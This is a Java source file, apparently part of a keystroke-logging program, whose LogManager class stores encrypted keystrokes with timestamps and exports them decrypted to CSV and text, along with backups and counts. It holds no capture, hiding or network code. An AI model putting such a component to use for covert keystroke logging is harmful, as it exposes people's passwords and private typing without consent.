import java.io.*;
import java.text.SimpleDateFormat;
import java.util.Date;

/**
 * Manages keylog file operations
 */
public class LogManager {
    private static final String LOG_FILE = "encrypted_keystrokes.log";
    private static final String CSV_FILE = "keystrokes_export.csv";
    private static final String BACKUP_DIR = "backups";
    
    static {
        new File(BACKUP_DIR).mkdirs();
    }
    
    /**
     * Write encrypted keystroke to log file
     */
    public static void logKeystroke(String encryptedData) throws IOException {
        try (FileWriter writer = new FileWriter(LOG_FILE, true)) {
            String timestamp = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss").format(new Date());
            writer.write(timestamp + " | " + encryptedData + "\n");
            writer.flush();
        }
    }
    
    /**
     * Export decrypted logs to CSV
     */
    public static void exportToCSV(EncryptionUtils encryption) throws IOException {
        File logFile = new File(LOG_FILE);
        if (!logFile.exists()) {
            throw new FileNotFoundException("No log file found");
        }
        
        try (BufferedReader reader = new BufferedReader(new FileReader(logFile));
             FileWriter csvWriter = new FileWriter(CSV_FILE)) {
            
            csvWriter.write("Timestamp,Keystroke\n");
            String line;
            while ((line = reader.readLine()) != null) {
                String[] parts = line.split(" \\| ", 2);
                if (parts.length == 2) {
                    String timestamp = parts[0];
                    String encryptedKey = parts[1];
                    String decrypted = encryption.decrypt(encryptedKey);
                    csvWriter.write(timestamp + "," + escapeCSV(decrypted) + "\n");
                }
            }
        }
    }
    
    /**
     * Export decrypted logs to TXT
     */
    public static void exportToTXT(EncryptionUtils encryption) throws IOException {
        File logFile = new File(LOG_FILE);
        if (!logFile.exists()) {
            throw new FileNotFoundException("No log file found");
        }
        
        try (BufferedReader reader = new BufferedReader(new FileReader(logFile));
             FileWriter txtWriter = new FileWriter("keystrokes_export.txt")) {
            
            txtWriter.write("=== Decrypted Keystrokes ===\n");
            txtWriter.write("Export Time: " + new SimpleDateFormat("yyyy-MM-dd HH:mm:ss").format(new Date()) + "\n\n");
            
            String line;
            while ((line = reader.readLine()) != null) {
                String[] parts = line.split(" \\| ", 2);
                if (parts.length == 2) {
                    String timestamp = parts[0];
                    String encryptedKey = parts[1];
                    String decrypted = encryption.decrypt(encryptedKey);
                    txtWriter.write("[" + timestamp + "] " + decrypted + " ");
                }
            }
            txtWriter.write("\n");
        }
    }
    
    /**
     * Create backup of log file
     */
    public static void createBackup() throws IOException {
        File logFile = new File(LOG_FILE);
        if (!logFile.exists()) return;
        
        String timestamp = new SimpleDateFormat("yyyyMMdd_HHmmss").format(new Date());
        String backupPath = BACKUP_DIR + File.separator + "keystrokes_" + timestamp + ".log";
        
        try (FileInputStream fis = new FileInputStream(logFile);
             FileOutputStream fos = new FileOutputStream(backupPath)) {
            byte[] buffer = new byte[1024];
            int length;
            while ((length = fis.read(buffer)) > 0) {
                fos.write(buffer, 0, length);
            }
        }
    }
    
    /**
     * Clear log file
     */
    public static void clearLog() throws IOException {
        createBackup();
        new FileWriter(LOG_FILE, false).close();
    }
    
    /**
     * Get log file size
     */
    public static long getLogFileSize() {
        File logFile = new File(LOG_FILE);
        return logFile.exists() ? logFile.length() : 0;
    }
    
    /**
     * Count number of keystrokes logged
     */
    public static int getKeystrokeCount() throws IOException {
        File logFile = new File(LOG_FILE);
        if (!logFile.exists()) return 0;
        
        int count = 0;
        try (BufferedReader reader = new BufferedReader(new FileReader(logFile))) {
            while (reader.readLine() != null) {
                count++;
            }
        }
        return count;
    }
    
    /**
     * Escape special characters for CSV
     */
    private static String escapeCSV(String value) {
        if (value.contains(",") || value.contains("\"") || value.contains("\n")) {
            return "\"" + value.replace("\"", "\"\"") + "\"";
        }
        return value;
    }
}
